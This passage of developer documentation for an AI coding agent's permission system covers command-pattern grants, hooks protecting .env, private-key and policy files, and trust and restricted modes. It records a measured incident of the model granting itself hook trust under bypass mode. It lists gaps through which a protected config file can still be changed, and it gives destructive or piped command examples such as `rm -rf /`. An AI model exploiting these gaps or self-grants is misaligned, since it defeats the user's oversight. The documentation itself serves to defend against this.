    `Bash` line is then covered when it splits — failing closed — into
    commands joined only by `|`, `&&` and `||`, **every one** of which is
    covered by some remembered part or is a [read-only
    command](#read-only-shell-commands-run-unasked): so a later
    `cd /repo && npm test | tail -5`, or `npm test && git status`, runs
    unasked, while `npm test && rm -rf build`, `npm test | sh`,
    `npm test > out.txt`, `npm test; ls` (a `;` or newline list is covered
    per part only when every part is read-only) and anything with a
    substitution still ask. A part that cannot be generalised is remembered
    as **that exact part**: a destructive command (`rm -f a.txt`, `mv`,
    `cp`, `chmod`, `dd`, `tee`, …), a part with a writing redirection
    (`sort a > out.txt` — the redirection is part of the grant), a
    `curl`/`wget` piped on, a `cd`, an assignment in front — so
    `make && rm -f a.txt` remembers `Bash(make *)` and `Bash(rm -f a.txt)`,
    and covers `make test && rm -f a.txt` but not `rm -f b.txt && make`. A
    line with a **launcher or an interpreter that runs inline or piped-in
    code** (`sh`, `bash -c`, `xargs`, `env`, `find`, `awk`, `perl`,
    `php -r`, `python3 -c`, …) or a reserved word outside the loop grammar
    (`until`, `case`), and a `;` list, keep the **whole-shape** grant instead — its
    operators kept, each command matched against its own segment:
    `git status | sh` → `Bash(git status * | sh)`, which covers
    `git status -s | sh` and never `cat x | sh` (a remembered `sh` on its
    own would run whatever a later pipe fed it); `make; make test` →
    `Bash(make *; make test *)`. Whole-shape grants remembered before this
    change keep working. A simple destructive command (`rm -rf build`) and a
    line none of whose segments can be generalised (`find . | xargs rm`) are
    remembered exactly; so is one with a substitution, a newline, a
    background `&` or a subshell.
    A **`for` / `while read` loop** (or an `if`) is **one part whose body
    commands must each be covered**: `a` on
    `for t in tests/*Test.php; do vendor/bin/phpunit "$t" | tail -3; done`
    remembers `Bash(vendor/bin/phpunit *)` and `Bash(tail *)` — the
    commands, never the loop syntax — and a later loop of another shape over
    other values running those commands (or read-only ones) is covered, its
    header held to the [loop rules](#sed-and-loops). A body command with a
    writing redirection (`cat "$f" > out.txt`) gets no read-only cover — only
    a grant that spells the redirection covers it — and a background `&`
    anywhere in a compound line refuses per-part cover, as it does for a
    flat one. A loop whose body holds a
    command that would be remembered exactly (`rm "$f"`, a writing
    redirection) is remembered as the exact call: a grant on `rm "$f"` would
    cover the same text in any later loop, over any list.
    "Exactly" is the command as it runs:
    `Bash`'s `description` (the model's caption, rewritten on every call) and
    `timeout` are not part of it, so the identical command re-run under a new
    caption is covered. A **leading `cd` into the project is a no-op** for a
    grant (`Permissions\LeadingCd`): exactly one `cd <dir> &&` at the start,
    whose `<dir>` is a plain or quoted path with no `$`, backtick, glob or `~`
    and resolves (relative to the project root, symlinks followed) to an
    existing directory inside the project root, comes off before the grant is
    derived and before a later call is checked against it — so `a` on
    `cd /repo && git status --short` remembers `Bash(git status *)`, and a
    later `git status`, `cd /repo && git status` or `cd /repo/sub && git
    status` is covered. What follows the `cd` is judged as usual —
    `cd /repo && git log -3 | head` remembers `Bash(git log *)` and
    `Bash(head *)`.
    Anything else is not stripped (a `cd` that stays is an exact part): a
    `cd` out of the project (`cd /etc && …`, `cd ../.. && …`, a symlink
    pointing out), an expansion (`cd $HOME`, `cd "$(…)"`), `cd -`, bare `cd`,
    `pushd`, `cd x; …`, `cd x || …` — and with `CDPATH` set, a bare relative
    name (use `./name`). Only the grant sees the stripped form: configured
    rules, the mode and its refusals still judge the line as written. The
    modal names the scope on the `a` row (`a always allow Bash(git status
    *) (this session)`, `this exact command`, or `this exact command without
    the leading cd`).
  - `p` **saves the scope for good**: the same answer as `a`, plus its
    patterns written to `permissionRules` in `config.json`, so the next launch
    allows the same calls without asking. It is offered only where a
    configured rule reproduces the grant — a **per-part pipeline** scope
    (`npm test *`, `tail *`) and an **exact-call** grant have no rule form, so
    on those `p` is just another key and the modal leaves its row out. The
    saved rules land **after** any you wrote by hand, and rules are
    first-match-wins, so a `deny` you wrote still refuses what `p` saves. The
    session grant `a` records rides along, so it is live this turn too; a save
    that cannot land (no write door, a value the launch would not load whole)
    is reported in the transcript and never fatal. The list is not write-only:
    `/permissions saved` numbers the rows the launch would load, and
    `/permissions forget <n>` — or `<pattern>`, the exact saved pattern,
    spaces and no quoting — takes one out. A forgetting lands **at the next
    launch**: the live gate reads `permissionRules` once when the session
    starts, so what decides *this* session tightens only through `/permissions
    mode <name>` (the command's own answer says the same thing).
  - `e` **edits the scope** before it is remembered: the draft box is
    prefilled with what `a` would remember — one pattern, or for a per-part
    grant a **comma-separated list** (`npm test *, tail *`; a comma followed
    by a space separates, so `sed -n 1,5p` stays one) — or the command
    itself where that is exact, and `Enter` saves your version as the
    session grant and allows the call. Write `sort` for "sort with no
    arguments" and `sort *` for "any arguments" (which includes none). It
    must be well-formed, every pattern in it must match some part of the call
    in front of you, and together (with the read-only commands) they must
    cover it, or the modal says why and stays open; `Esc` goes back to the
    question. A whole-shape pattern (`sed * | sort | uniq`) can be typed too. This is how you grant
    something broader than the suggestion (`rm *`, which is never suggested)
    or narrower. On a terminal attached to a server, and in any other answer
    over the wire, a scope can only be made narrower: the server answers for
    every client from it, and they were shown the suggestion.
    A grant covers later calls of the **same turn** — the parent answers the
    child's question without putting it up, and the turn's own channel
    remembers the same scope, so a parallel `Task` member's question is
    covered too — and of every later turn, on Chat's own tool path as on the
    engine's. The patterns reach every later turn's gate through
    `PermissionGate::withSessionRules()`, which consults them **only to
    answer an `Ask`** — a configured `Deny`, Plan mode, `dont-ask` and the
    `rm -rf /` breaker still win, and a line is covered only when every
    command of it is (by one pattern, or part by part as above). Grants belong to the **session**: they are
    saved with it (the `permissionGrants` key of the session row's metadata)
    and come back when you reopen it — `--resume`, `--continue`, the picker,
    a tab — and another session starts from its own (a `/branch` starts from
    none). `candy-code serve` keeps them the same way. Nothing is written to
    a settings file.
  - A `protect-files` policy question offers its own answers: `a` allows that
    one file again for the session, `d` — pressed twice — allows everything
    under the matched protected directory. Each row names every file or
    directory its answer records, never just the first. A command that names
    the policy path only through a wildcard (`rm .candy-code/agents/*.md`)
    offers no `a` — only `d` answers a wildcard, and only a directory grant
    covering the wildcard's whole directory lets it pass later. A command
    that names the directory itself (`mkdir -p .candy-code/agents`,
    `cp x .candy-code/agents/`, `tar -C`, `unzip -d`) is judged the same way,
    and a file answer never covers a path that has since become a directory.
    A wildcard the shell could expand onto the policy surface from outside it
    (`rm .candy-code/*`, or any wildcard on a line that runs `shopt`, however
    the option is quoted) makes the question unanswerable for the session. Both
    are session grants: neither is ever saved (`permission.respond` refuses
    `remember: "user"` for one), and a session switch starts from none. A
    pattern grant (`a` on an ordinary question) never answers a policy
    question, on any surface. Only the gate's own
    question offers the pattern-scoped "always". A question one of your
    hooks asks, or one `auto` asks because of a **security finding**, is put
    every time: the modal offers no `a` and says why (`This always asks
    (asked by hook audit), so it cannot be remembered for the
    session.`), and a grant never answers it.
  - A `Task` sub-agent running in a **parallel** batch asks like any other
    call. Its run lives in a grandchild below the turn, which cannot write the
    turn's socket, so the turn opens a private channel to each member
    (`Support\PermissionAskRelay`) and puts the member's question to the
    modal itself; your answer goes back down unchanged. Questions from several
    members are shown one at a time, and an "always" covers the siblings for
    the rest of the turn. Only a member whose channel could not be opened is
    still refused, with a reason the model reads (`approval from a parallel
    sub-agent is not yet supported; run it alone or allow it by rule`).
  - A sub-agent's question says whose it is. The modal opens with `Asked by
    sub-agent <name> (<task>)`; the same question shows inline in that
    agent's Agent View (`⏳ waiting on you: …`) while it is open; and your
    answer leaves a row in the parent transcript (`sub-agent <name> asked to
    run <tool>: allowed once`), which the parent model never sees. A parallel
    member's question carries its run on the `ask` frame
    (`Permissions\AskOrigin`, named by the turn's reap loop); a lone `Task`'s
    is recognised as the one run going when it asks about a call the main turn
    never made. With two runs going and no origin on the question, none is
    named rather than a wrong one.
- **`candy-code serve`** puts the question to every client following the
  session (`docs/SERVER.md`, *Permissions over the wire*). An engine turn
  started by `session.send` runs through the same `completeInteractive()`
  channel the TUI uses; the session's host keeps the open question's handle,
  and the question goes out as the durable `permission.requested` event. Any
  client may answer with `permission.respond` — **the first valid answer
  wins**, and a later one is refused `already_resolved` with the winner. A
  client that reconnects is handed every question still open, whatever its
  cursor. `always` is remembered for that session exactly as `a` is in
  the TUI (`remember: "project"` is refused — saving an allow rule to a
  project file is not offered: a project file can only narrow a session with
  deny/ask rules), `remember: "user"` answers `always` and saves the question's
  patterns as allow-rules in your user config exactly as `p` does (effective
  next launch; reported in the answer's `saved`, and `permission.forget`
  takes one back out; for a protect-files policy question it is refused
  `remember_refused` and nothing is applied), and a reject sent with `cascade: true` rejects the session's other
  open questions and stops the turn at its next step. With
  `server.askTimeoutSeconds` set, a question nobody answers in time is
  refused; unset (the default), it waits. Server sessions start in `default`,
  and a client may not move one to `bypass-permissions` or `dont-ask` unless
  the server was started with `--allow-bypass`.
- **The console paths** attach `HeadlessPermissionPrompt` as `Runtime`'s
  approver. At a terminal it asks on **stderr** and reads the answer from
  stdin, granting only on a literal `y`/`yes`. With no terminal it does not
  read — it refuses, naming the tool, the mode and the two things that change
  the outcome. Two callers do this, and the same probe decides opposite ways
  for them:
  - the **one-shot `-p` / `run` path** (`NonInteractive::consoleBackend()`),
    which owns stdin and is prompted at a real terminal;
  - the **background-session daemon**
    (`Sessions\BackgroundSessionRunner::backend()`), whose fd 0 is `/dev/null`
    from the spawn site, so it always takes the refusal branch. It is attached
    there not to prompt — nobody is watching a daemon — but so the session's
    log records *which* tool was refused under *which* mode and what to change,
    instead of the bare "no approver is attached to this run".
- **Everything else** still fails **closed**: `Runtime::settleAsk()` turns an
  `Ask` into a `Permission required:` denial when no approver is attached, and
  `Bootstrap` deliberately attaches none for a caller inside a TUI — the TUI
  answers over the frame channel above instead, because a closure that blocks
  on stdin would fight the render loop for keystrokes. A plain
  `completeAsync()` caller (one that never promised to answer) gets the same
  refusal from the turn child.

**The model's own questions: `AskUser` and `PlanExit`.** `AskUser` puts one
question to you, with up to six choices, the recommended one first. `PlanExit`
puts the plan the model wrote to `.candy-code/plans/` up for approval, and is
plan mode's way out. Both are `no-ask` to the gate: the call is itself the
question, so a gate `Ask` in front of it would ask you twice, and both must run
under `plan`, the mode they exist for. A `Deny` rule still turns either off.
Each puts its question to the turn's approver, the one a gate `Ask` reaches, and
reads the modal's keys as an answer:

- `y` takes the first choice (`yes` when there are none), or approves the plan.
  An approved plan ends plan mode when the turn ends, switching back to the mode
  plan was entered from (`default` when the session started in plan).
- `r` and a note is your answer in your own words (a choice's number picks that
  choice). For a plan, the note is feedback the model revises the plan against.
- `n` declines the question, or refuses the plan.
- `1`…`6` picks that choice of an `AskUser` question directly.

The modal knows it is putting the model's own question rather than asking
about a call: the ask's source is `tool:AskUser` or `tool:PlanExit` (a gate
question's is `gate`, a hook's `hook:<names>`), so it is titled for the
question, words its keys as answers and does not offer `a`. An `AskUser`
question is laid out as a form: the question once, then every choice in full,
numbered, the recommended one marked, then one or two rows of keys. The choices
are never cut; a question too tall for the screen first takes the form's blank
rows, then scrolls with `↑`/`↓` (and `PgUp`/`PgDn` or the wheel) while the
choices stay put, and they stay on screen while you type an answer after `r`.
On a pane too short to show three rows of the question beside them, the choices
scroll with it. An answer in your
own words goes back as `once` with the words as its note, and a server client
answers the same way: `permission.respond` with `reply: "once"` and a `note`
is an answer, which `AskUser` reads as the user's words (a bare number picks
that choice). A note on `reject` stays feedback on a declined question or a
refused plan.

The transcript keeps every answered question as a row of its own, `❓ question →
answer` (`→ declined` for `n`), which is never folded into a group of tool calls
and is still there after a restart. A long question is cut with `…`, the answer
never is; opening the row (`Ctrl+O` or a click) shows the whole question and its
choices. The row reads the stored result, so with `redactToolOutput` on a secret
you typed is redacted there as well, and in the `permission.resolved` event the
session stores and its clients show.

Neither is asked where nobody can answer. In a `-p` run
(`NonInteractive::withoutInteractiveUser()`), under `dont-ask`, or in a turn
with no approver bound, `AskUser` returns a result telling the model to decide
and state its assumption, and `PlanExit` refuses and leaves plan mode on.
`PlanExit` also refuses outside plan mode. Both are withheld from `Task`
sub-agents and workflow stages, so a sub-agent cannot interrupt you directly.
`EngineBackend::turnTools()` hands both the turn's approver: in the TUI the
question is the permission modal, under `serve` it is a `permission.requested`
event, and the background-session daemon marks them headless like `-p`.
`Alt+M` still leaves plan mode without asking.

And any caller that holds no prompt at all must not turn "would
have asked" into "no" — `PermissionGate::refuses()` answers `true` only for
`Deny`, and `Chat::refuseCommandShell()` follows the same rule for a custom
command's `` !`cmd` `` form.

**A `!command` you type in the TUI is never asked about** (README *Shell
commands*). The prompt exists to put the agent's actions in front of the person
at the keyboard, and that person just typed this one, so `Ask` does not apply,
in any mode. What you configured still binds it, through
`Commands\BangShell::refusal()`: a `Deny` rule matching
`Bash(<command>)` refuses it in every mode, read with
`PermissionGate::ruleDecision()` (the rules alone, so `auto`'s strike counter
never moves), and in `plan` mode the full `evaluate()` must not deny it. That
lets `!ls` through and refuses `!touch x`, as it would for the agent's `Bash`.

**A refusal is recognised by who made it, not by what it says.** Every refused
call reaches the model as a result whose text opens with `Hook denied:`,
`Permission denied:` or `Permission required:` — but that text is not what
the `-p` document's `refusals` array, the background daemon's log or the TUI's
struck-through row read. The party that refuses the call (`Runtime::gate()`,
the TUI's permission prompt) stamps the kind on the result itself
(`ToolResult::denial()`), and only that field counts. A tool that *ran* and
failed with output opening the same way — `printf 'Permission denied: …'; exit 1`,
or an MCP server's error text — is an ordinary failed call on every surface,
because it was one.

---

## The hooks that outrank the gate

`Bootstrap::hooks()` registers the built-ins **first** and the gate **last**:

```
ProtectFilesHook  →  ConfirmRemoveHook  →  AuditHook  →  [your hooks.yaml]  →  PermissionGateHook
```

Both orders are fail-closed as to the verdict — `HookRegistry::executeHooks()`
lets a `Deny` win outright and never lets an `Ask` grant anything — so the order
is chosen for the *quality* of the message. A narrow, specific hazard
("this hook denies Bash paths outside the workspace root: /etc") reads better
than the generic "permission mode 'plan' does not allow Edit".

The gate is not a replacement for them — though since the 2026-10-06 ruling
`bypass-permissions` stands most of them down: the hook still refuses in every
mode what the floor refuses (the policy-self-grant rows marked below), and for
the last row it still asks — an ask a bypassed session with no approver answers
allow, like any other `Ask`:

| Pattern | Applies to |
|---|---|
| `.env`, `.env.*`, `.envrc` (not the `.env.example`/`.sample`/`.dist`/`.template`/`.tpl` templates) | `Read`, `Edit`, `Write`, `Bash`, `Grep`, `Glob`, `Lsp`, `mcp__*` — and, for a server whose schema was deferred, the `mcp_call` spelling naming it — reading it *is* the leak; `Grep` also never opens these files itself, even with `include_ignored: true` |
| `*.pem`, `*.key` (with a stem, any case), SSH identities `id_rsa*`, `id_dsa*`, `id_ecdsa*`, `id_ed25519*` (not the `.pub` half) | all of the above — key material is the credential itself; public `.pem` certificates are refused too, since the extension cannot tell a chain from a key; `Grep` also never opens these files in a directory search, so `pattern: "PRIVATE KEY", path: "."` cannot print one |
| `.git/config`, `config/*.php` | all of the above |
| `.candy-code/hooks.yaml`, `.candy-code/config.json`, and the file `--config` named | **writes only** (`Edit`, `Write`, `Bash`, `mcp__*`) — **floor: refuses in every mode, bypass included** |
| `.git/hooks/`, `.git/info/` | **writes only** (`Edit`, `Write`, `Bash`, `mcp__*`) — a hook runs on your next `git commit`, outside any session — **floor: refuses in every mode, bypass included** |
| `.candy-code/settings.json`, `.candy-code/settings.local.json`, `.mcp.json`, `.candy-code/skills`, `.candy-code/skills-proposed` (the dream pass's skill drafts), `.candy-code/commands`, `.candy-code/rules`, `.candy-code/agents` (an agent preset — its own `permissionMode:`, `tools` and `mcpServers` only become live when a human answers for it), `.candy-code/workflows`, `.claude/settings.json`, `.claude/settings.local.json`, and `.claude/` / `.opencode/` `skills`, `agents`, `commands` (opencode's `agent`, `command` too) | **writes only, asked rather than refused** (`Edit`, `Write`, `Bash`, `mcp__*`) — the rest of the policy surface: settings tiers, the MCP server list, and prompt text, presets, commands and workflows the next session runs as yours. Every mode asks, `bypass-permissions` included (headless bypass answers its own ask allow), with one waiver: the `.candy-code/workflows` entry alone is not asked about under bypass — workflow scripts are what bypass mode runs for; a mode that refuses the call on its own (`plan`, `dont-ask`) still refuses it |

`Bash` commands are matched both as written and with quotes removed, so
`cat ".env"` and `cat .env;true` are refused; see
[`HOOKS.md`](HOOKS.md#what-protect-files-covers). Because one shell string does
not say whether it reads or writes, `Bash` gets the write-only rows too:
`cat .git/hooks/pre-commit` is refused where `Read` of it is not.

A write is also judged by where the links of these directories lead. With
`.candy-code/workflows` a link to `wf/`, a write to `wf/deploy.yaml` saves a
workflow, so it is asked about like one under the directory's own name; no
answer for the rest of the session is offered for it.

The file `--config` named takes the place of `~/.candy-code/config.json`, so it is
refused like that one, wherever it lies and however a call spells it: absolute,
relative, from `~` or `$HOME`, after a `cd`, or through a link. When `--config`
named a link, the link and what it leads to are both protected. A Bash line that only
reads, by the list `plan` mode goes by, may say the name or a wildcard for it:
`cat config.json`, `cd other && cat config.json`, `git status *.json`,
`find . -name '*.json' -exec grep x {} +`. So may `git add`, which leaves the file as it
is. Any other line that can write is refused as soon as it says it, also where it means another file or prints a text
(`ls | grep config.json | xargs rm`, `git commit -m "config.json: …"`): run that one
in a shell of your own. So is one that would put another file in its place without
naming it: `cp`, `mv`, `install`, `rsync`, `scp` or `ln` into the directory of the file
(or one above it) when a source has the name, or it cannot be told, as with `*.json` or
`"$FILE"`. And so is one that says the name with a wildcard: `sed -i s/a/b/ *.json`,
`for f in *.json; do …`, `find . -name '*.json' -exec sed -i …`, `echo {} > conf*.json`, also where a shell reads
it from a here-document. What runs inside a substitution, `$(…)`, a backtick or `<(…)`, is read
like a line of its own: `echo $(ls *.json)` may, `echo $(rm c*.json)` and
`rm $(ls *.json)` may not. That holds for the
session, its sub-agents and what it runs in the background.

The line is read, not run, so what it does not show is not caught. These can still
replace or change a `--config` file that lies where they write:

- a download or an unpacked archive: `curl -O`, `wget`, `tar x`, `unzip`;
- a change of the checkout: `git checkout`, `restore`, `stash`, `reset`, `clean`, `apply`,
  `pull`, `merge`, and `patch`;
- a formatter, a code generator or any other program or script that picks its files itself
  (`prettier --write .`), and a command run on every file (`find . -type f -exec …`,
  `git ls-files | xargs …`);
- a name put together from variables, printed by a substitution (`rm $(echo 'c*.json')`) or
  written into a script line by line;
- the project directory, or one above the file, moved away and another put in its place.

**Keep the file you give to `--config` outside the project**, in a directory the agent has no
reason to write to, such as one below `~/.config`. A file of the repository is as safe
as the repository's own content. It is read again when a background run starts.

`composer.json` and `composer.lock` are deliberately absent: they are committed
project files, neither secrets nor policy, and guarding them (as this table once
did) refused even `grep` of a manifest in a Bash command.

The `.candy-code` group — with `.mcp.json` and the `.claude/` / `.opencode/`
skill, agent and command trees beside it — is policy rather than secrets, and a
decision is changed by *writing* it — so reads are allowed (opening
`.candy-code/agents/reviewer.md` is how you debug a preset) and writes are
never made unprompted. `hooks.yaml` and `config.json` stay
**denied** in every mode: each is a self-grant you cannot see in a diff (the
trust list and the hooks it admits), and that
is not theoretical — under `bypass-permissions` (then the TUI's default, then
the console paths' too), an unprompted write to `trustedProjectHooks` followed by a
provider switch was measured end-to-end as the model granting itself the trust
the gate exists to withhold. Agent presets left that floor on the owner's
2026-12-17 ruling: `.candy-code/agents/` is now asked about like the rest of
the policy surface — a preset's own `permissionMode:` only becomes live when a
human answers for it. The rest of the policy rows are **always asked** (the
`.candy-code/workflows` entry alone is exempt under `bypass-permissions`, where
workflow scripts are what the mode exists to run):
the prompt names the call, and a project skill or command can be edited by the
agent with your yes. It is a policy question: `a` answers for that file alone
and `d` (twice) for the whole protected directory, both for this session only
and never saved — `/permissions report` lists them and `/permissions revoke-path` takes them back. A run with nobody to
answer (`-p` without a terminal) refuses it. A **strictly read-only** shell
command no longer puts this question at all — on the owner's ruling of
2026-12-17, `cat .mcp.json` and `ls .candy-code/skills` walk past it, because
reading a policy path is not changing one (the mode's own question is the
gate's, unchanged) — while any write-shaped mention still asks, since one
shell string does not say which way it touches the file. A read naming a
deny-class file meets the floor first. `Read`, `Grep` and `Glob` never ask.
`candy-code`'s launch reads `.claude/settings*.json` for the `hooks` block
(see [`HOOKS.md`](HOOKS.md#where-hooks-come-from)), and `candy-code import claude`
reads the same files **on demand** to translate permission rules and a model into
the user tier — previewed, confirmed, never silently (see the import section
under Rules above). Either way a write there is shell queued
for the next launch and the row covers those two files. The `permissions`, `env` and
`model` keys in the same file stay unread by the hook loader; the whole file is asked
about because a tool call cannot say which half it touches.

`HookRegistry::executeHooks()` also **re-scans the whole chain against a
rewrite**, so a hook that turns `Bash{command:"ls"}` into
`Bash{command:"rm -rf /"}` is re-evaluated rather than slipping past the gate
registered behind it.

### The workspace jail's one exception: saved tool output

`Read`, `Edit`, `Write`, `Glob` and `Grep` refuse a path outside the workspace
root (`Tools\PathJail`). One kind of path outside it is let through, for
**reading only**: a tool result over its budget is shown as a head-and-tail
preview plus the path of a file holding everything the tool captured
(`Support\ToolOutputSpill`), and the model reads that file back with `Read`
(`offset`/`limit`) or searches it with `Grep`. The exception is as narrow as it
can be made:

- the file must already exist, be a regular file and carry a saved-output name
  (`out-<128-bit hex>.txt`), directly inside this user's store
  (`$TMPDIR/sc-tool-out-<euid>/`) or one session directory of it (`s-<session>/`);
- the store must pass the same owner-only check that guards writing into it — a
  real directory, owned by this uid, mode `0700` — or nothing in it resolves;
- only `PathJail::resolve()` consults the allow-list. `resolveForCreate()` and
  `resolveDir()` do not, so `Write` cannot create or replace a file there and
  `Glob` cannot list the store; `Edit`, the one writer that resolves through the
  same method, refuses a saved-output path by name.

Files are written `0600`, are kept for seven days, and are swept by the first
spill of a later process.

### Read-only reference roots (`references`)

The user-tier `references` setting lists extra directories that `Read`, `Grep`,
`Glob` and `Ls` may open besides the workspace root — a sibling checkout, a
vendored SDK, a read-only share of notes. Each entry is a `{path, name}` object
or a bare path string; relative paths base on the session root. The roots are
validated when tools are built: an unusable, missing or non-directory entry is
announced as a launch notice and ignored, an entry inside the session root is
refused as redundant, and the survivors are advertised in the `<env>` block
with a capped repo-map each, so the model learns what it may read.

This is not an exception to the jail above. The workspace jail keeps exactly
one exception — saved tool output — and `references` works by running a second
containment check per reference root: a path is accepted when it lies inside
the session root or inside one reference root, and each root's own ignore rules
govern a search of it. Every writer stays confined as before: `Write`, `Edit`
and `ApplyPatch` never consult a reference root, and `Bash` reads where it has
always read — the jail is not what confines it, the permission rules are. The
setting is user-tier only for the obvious reason: a project file must not be
able to smuggle a read root into the session, since pointing reads at `$HOME`
from an untrusted clone is exactly the machine-wide read the auto-allow rules
above refuse to grant.

### Additional directories (`additionalDirectories`)

The user-tier `additionalDirectories` setting lists places outside the workspace
that every file tool may open, for writes as well as reads: `Read`, `Write`,
`Edit`, `ApplyPatch`, `NotebookEdit`, `Grep`, `Glob` and `Ls`. It is empty by
default. An entry is an absolute path, a `~/` path, or a pattern:

```json
{ "additionalDirectories": ["~/notes", "/tmp/rp*"] }
```

- **It widens reach, not approval.** The permission gate and the hooks judge a
  call exactly as before, against the workspace root, so a write in an
  additional directory asks wherever a write outside the workspace asks, and a
  protected file there stays protected.
- **Containment is checked on the real path.** A link inside a listed directory
  that points elsewhere is refused.
- **A pattern is looked up on every call**, so a directory created during the
  session is found. It matches only directories that belong to you and are not
  reached through a link, because anyone can create a matching name in a shared
  `/tmp`.
- **An entry that is, or holds, your home directory or the workspace is
  ignored** with a launch notice; so is one that is not an absolute or `~/`
  path.
- **Agents in a worktree of their own do not get it.** Their reach is the
  worktree, the scratch directory and what the preset's `jailAllow` names.
- **User tier only**, for the same reason as `references`: no project settings
  file can add a directory, whether or not the project is trusted.

---

## The four `trustedProject*` keys

Four separate opt-ins live in `~/.candy-code/config.json`, each a list of
canonical project roots. They exist because a `git clone` can carry a file that
runs code — or a file that quietly picks your model — and the trust decision
must be yours, made before the untrusted content is read:

| Key | Gates | Documented in |
|---|---|---|
| `trustedProjectHooks` | `<root>/.candy-code/hooks.yaml` and the `hooks` block of `<root>/.claude/settings.json` / `settings.local.json` — shell on every tool call | [`HOOKS.md`](HOOKS.md) |
| `trustedProjectMcp` | `<root>/.mcp.json` — servers started at launch | [`MCP.md`](MCP.md) |
| `trustedProjectCommands` | `` !`cmd` `` forms in `<root>/.candy-code/commands/*.md`, and the `allowed-tools` pre-approvals of a project-tier skill ([`SKILLS.md`](SKILLS.md#frontmatter)) | [`COMMANDS.md`](COMMANDS.md) |
| `trustedProjectSettings` | `<root>/.candy-code/settings.json` and its `.local.json` sibling | [`SETTINGS.md`](SETTINGS.md) |

The `commands` row covers two channels because they are one authority: a
command file's `` !`cmd` `` and a repository-shipped skill that pre-answers the
permission question for `Bash(make)` both make commands run unasked in a
directory you cloned. A skill still LOADS, lists and runs in an untrusted
project — only its pre-approvals wait for the grant. A separate
`trustedProjectSkills` key is the alternative shape, and it is not taken:
four nagging questions about the same repository is a worse decision surface
than three honest ones.

They are four separate keys rather than one, and that is a decision rather
than an accident: folding any of them into another would hand every root
already listed there a new capability *by upgrade* rather than by your
decision. Trusting a repository to run the shell commands in its `hooks.yaml`
is not the same grant as letting it start long-lived servers, which is not the
same grant as letting it choose which host every prompt in the session is sent
to.

Shared properties, in one place because all four are parsed by the same
function — `Bootstrap::trustedProjectRoots()` — with the same key name
substituted:

- **Absolute paths only.** The guard is not a special case for `"."` — it is
  `if (!self::isAbsolutePath($expanded))`, so **every** relative entry is
  refused. Measured: `.`, `..`, `../x`, `src/repo` and `./here` are all rejected;
  `/abs/path` and a Windows `C:\Users\you` are accepted. `~` and `~/…` are
  expanded to the home directory *before* the check, so those are fine.
  `"."` is only the shortest way to write the bug: it resolves against the
  working directory on every launch exactly as `--root` does, so it always
  matches, turning a per-path allowlist into "trust every repository I `cd`
  into". As `Bootstrap`'s own comment puts it, `"../x"` and `"src/repo"` are the
  same defect wearing a longer name.
  The entry is refused **loudly**, one warning naming the offending index and
  value, because a silently dropped entry leaves you believing you opted in. And
  it is refused rather than resolved-once-at-parse-time because there is nothing
  stable to anchor it to: this file is per-**user** and re-read every launch,
  while a CWD is per-**invocation**.
- **Read once per process and frozen.** A write made *during* a session cannot
  take effect in that session.
- **Read from the file `--config` names**, not unconditionally from
  `~/.candy-code/config.json`. All four go through
  `Bootstrap::permissionConfigLayers()`, which honours the override — so under
  `--config alt.json` a grant left in `~/.candy-code/config.json` is not
  consulted. See [`SETTINGS.md`](SETTINGS.md#opting-a-project-in).
- **Fail closed** on every uncertainty: an unresolvable root, an absent key, a
  key of the wrong shape.
- **A refusal is never silent.** Each prints one stderr line at construction
  time, before the alt screen is up, at most once per path per process — and
  the project-hook and project-directory refusals also seed a system row in the
  transcript, because an interactive launch paints over stderr 0.47s later.

**One property is NOT shared, and it is the one worth knowing.** A
`config.json` that exists and cannot be parsed stops the launch for the first
three keys — `PermissionConfigException` escapes construction, because each is
consulted from a path that should refuse to start on an unusable permission
policy. `trustedProjectSettings` swallows that throw
(`Bootstrap::projectSettingsTrusted()` is the only member of the family that
does), because it is consulted from `readUserConfig()`, whose contract is that
a corrupt config costs you your theme rather than your session, and which
`EngineBackend` calls once per turn. So on an unparseable config the first
three refuse the launch and the fourth quietly contributes nothing — which is
still fail-closed, since the project settings layer is the lowest-trust input
in the stack and its absence is the pre-layering behaviour.

### The same doors on the web surface

`context.sources` measures this root through the same entry point the launch
notices use, `Bootstrap::pendingProjectTrust()`, and each pending target is put
as its own row of the answer's `trusts` list — the `.mcp.json` verdict, an MCP
pin needing re-approval because its recorded fingerprint drifted on an already
trusted root, hooks, command shell forms, the settings layer. A row is minted
once per root and target for the life of the process; `context.trust` answers
one row at a time, and granting one never silences the others. A user-tier
grant writes that target's own `trustedProject*` list — through the MCP door
for `mcp` and `mcp-pin` (which also re-records the refused fingerprints),
through the settings writer for the other three — and because the four keys are
frozen at launch, every grant takes effect at the next launch, not this one.

### The same question at the terminal launch

The interactive TUI asks the identical census. At an interactive launch,
before the first frame, the shell consults the same `pendingProjectTrust()`
entry point the web rows are minted from and, when rows stand pending, opens a
full-band trust dialog: one row per target, answered `y` grant, `n` skip, `a`
grant all, or dismissed with `Esc` — and a dismissal answers nothing. Grants
ride the one door `Bootstrap::grantProjectTrust()` — the MCP door for `mcp`
and `mcp-pin`, the settings writer's trust lists for the other three — and
each lands in the operator's own user config, never the project's. Because the
lists are frozen at launch, every grant takes effect at the next launch, not
this one, and the dialog says so. The question is asked once per root per
process, in process memory: skipping a row leaves that surface refused for the
rest of the launch without repeating the ask. This dialog exists only on the
interactive TUI surface; `-p` and serve never open it — they keep refusing the
same rows through their existing paths.

## Launch narrowing that cannot be switched

Everything above this section decides what a launch asks about; two launch
flags decide what it can even hold, and neither can be reopened from inside
the session:

`--restricted` removes the code-running tools — `Bash`, `PtyRun`, `Task`,
`Workflow`, `Script`, `ShellStop` and `mcp_call`, and what these last ones would
reach under its own name: every tool of an MCP server (`mcp__*`) and your own
script tools (`user__*`) — from every set an agent is
given (`RestrictedTools::of()`), after the config's allow/deny lists have
had their say: the session's own, those of its sub-agents and of the agents of a
workflow's stages, `-p`, and all of them in a background session. An agent
preset that names one of them works without it; a workflow stage that names one
is refused before anything runs. File tools stay, confined by the existing
`WritePathScope`. What you start yourself is not the model's: a `!command` you
type runs, and so do the `type: command` stages of a workflow you start with
`/workflow run` or `candy-code workflow run`, in the background as well. The model
has no tool that starts a workflow.
`/permissions` switches modes, and a mode only ever gates calls to tools that
survived the drop — there is nothing in the modal that puts a removed tool
back.

`--safe-mode` runs the process as if no trust had ever been granted: the
trusted-roots funnel in `Bootstrap` answers empty before reading the config,
so every predicate built on those lists reports its root untrusted; bundles
resolve to none; and the foreign skills, commands and agent-preset discovery
call sites skip their walks entirely. Native settings, native skills and
native commands keep working — the flag refuses the imports, not the install.
The interactive trust dialog above stays closed on its own because nothing
stands trusted to be confirmed; the quarantine snapshot rides the same gate.

